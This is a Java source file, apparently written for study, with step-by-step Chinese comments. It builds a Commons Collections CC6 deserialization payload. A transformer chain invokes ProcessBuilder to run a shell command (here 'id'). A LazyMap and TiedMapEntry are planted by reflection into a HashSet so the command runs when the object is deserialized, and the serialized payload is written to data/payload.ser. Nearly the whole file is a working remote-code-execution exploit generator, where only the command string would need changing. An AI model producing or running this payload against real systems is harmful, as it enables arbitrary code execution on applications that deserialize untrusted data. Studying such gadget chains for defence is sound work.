import org.apache.commons.collections.Transformer;
import org.apache.commons.collections.functors.ChainedTransformer;
import org.apache.commons.collections.functors.ConstantTransformer;
import org.apache.commons.collections.functors.InvokerTransformer;
import org.apache.commons.collections.map.LazyMap;
import org.apache.commons.collections.keyvalue.TiedMapEntry;
import java.io.*;
import java.lang.reflect.Field;
import java.util.HashMap;
import java.util.HashSet;
import java.util.Map;

public class CC6PayloadBuilder {
    public static void main(String[] args) throws Exception {
        // 1. 组装 Transformer 链（和 CC1 完全一样）
        Transformer[] transformers = new Transformer[]{
                new ConstantTransformer(ProcessBuilder.class),
                new InvokerTransformer(
                        "getConstructor",
                        new Class[]{Class[].class},
                        new Object[]{new Class[]{String[].class}}
                ),
                new InvokerTransformer(
                        "newInstance",
                        new Class[]{Object[].class},
                        new Object[]{new Object[]{new String[]{"id"}}}
                ),
                new InvokerTransformer("inheritIO", new Class[0], new Object[0]),
                new InvokerTransformer("start", new Class[0], new Object[0])
        };
        Transformer chain = new ChainedTransformer(transformers);

        // 2. 把 ChainedTransformer 放入 LazyMap。
        // LazyMap 的特点是：调用 lazyMap.get(key) 时，如果 key 不存在，它会调用 factory.transform(key) 生成 value。
        // 这里的 factory 就是我们前面构造好的 ChainedTransformer。
        // 所以后续只要能让程序自动调用 lazyMap.get(key)，而 key 不存在时就能触发 ChainedTransformer.transform()。
        Map lazyMap = LazyMap.decorate(new HashMap(), chain);

        // 3. 创建 TiedMapEntry 实例，把 LazyMap 和 key 绑定在一起。TiedMapEntry 通过 getKey() 获取 key，通过 getValue() 获取 LazyMap.get(key)。
        // 当程序调用 entry.hashCode() 时，它会先调用 entry.getValue()，而 entry.getValue() 又会调用 lazyMap.get(key)。
        TiedMapEntry entry = new TiedMapEntry(lazyMap, "foo");

        // 4. 创建一个 HashSet 实例，作为反序列化触发点。
        // HashSet 内部使用 HashMap 保存元素，HashSet 的元素会作为内部 HashMap 的 key，数据结构类似这样：[ {"key": "value"} ]。
        // 反序列化 HashSet 时，会调用 HashSet.readObject() 把元素重新放回内部 HashMap。
        // HashSet.readObject() 会调用 HashMap.put(key, value)。
        // HashMap.put(key, value) 会调用 key.hashCode() 计算 key 的哈希值。
        // 所以如果 HashSet 的元素是 TiedMapEntry，反序列化时就会间接触发 entry.hashCode()。
        // 这里创建一个 HashSet 实例，容量为 1，添加 "bar" 元素到 HashSet 中作为占位元素。
        // 不直接 set.add(entry) 是因为 HashSet.add(entry) 也会调用 entry.hashCode()，导致链条在本地构造 payload 时提前触发。
        HashSet set = new HashSet(1);
        set.add("bar");

        // 接下来是就是 CC6 中最核心的部分，如何把 TiedMapEntry 放入 HashSet 中。
        // 4.1 先通过 Java 反射，获取 HashSet 类中名为 "map" 的成员变量（Field）
        Field f = HashSet.class.getDeclaredField("map");
        // 4.2 允许操作 map 成员变量（Field）
        f.setAccessible(true);
        // 4.3 从 set 对象中取出它内部的 map 字段的值，并强制转换成 HashMap 类型，赋值给 innerMap 变量，也就是把 set 内部的 HashMap 取出来
        HashMap innerMap = (HashMap) f.get(set);
        // 4.4 通过 Java 反射，获取 HashMap 类中名为 "table" 的成员变量（Field）
        Field tf = HashMap.class.getDeclaredField("table");
        // 4.5 允许操作 table 成员变量（Field）
        tf.setAccessible(true);
        // 4.6 从 innerMap 对象中取出它内部的 table 字段的值，并强制转换成 Object[] 类型，赋值给 table 变量，也就是把 HashMap 内部的 table 数组取出来
        Object[] table = (Object[]) tf.get(innerMap);
        // 4.7 从 table 数组中取出第一个元素，赋值给 node 变量，也就是把 HashSet 中的 "bar" 元素取出来
        Object node = table[0];
        // 4.8 通过 Java 反射，获取 Node 类中名为 "key" 的成员变量（Field），也就是把 HashSet 中的 "bar" 元素的 key 取出来
        Field kf = node.getClass().getDeclaredField("key");
        // 4.9 允许操作 key 成员变量（Field），也就是把 HashSet 中的 "bar" 元素的 key 取出来
        kf.setAccessible(true);
        // 4.10 把 entry 赋值给 node.key，也就是把 HashSet 中的 "bar" 元素的 key 取出来
        kf.set(node, entry);

        // 5. 序列化
        try (ObjectOutputStream out = new ObjectOutputStream(
                new FileOutputStream("data/payload.ser"))) {
            out.writeObject(set);
        }
        System.out.println("payload.ser 已生成");
    }
}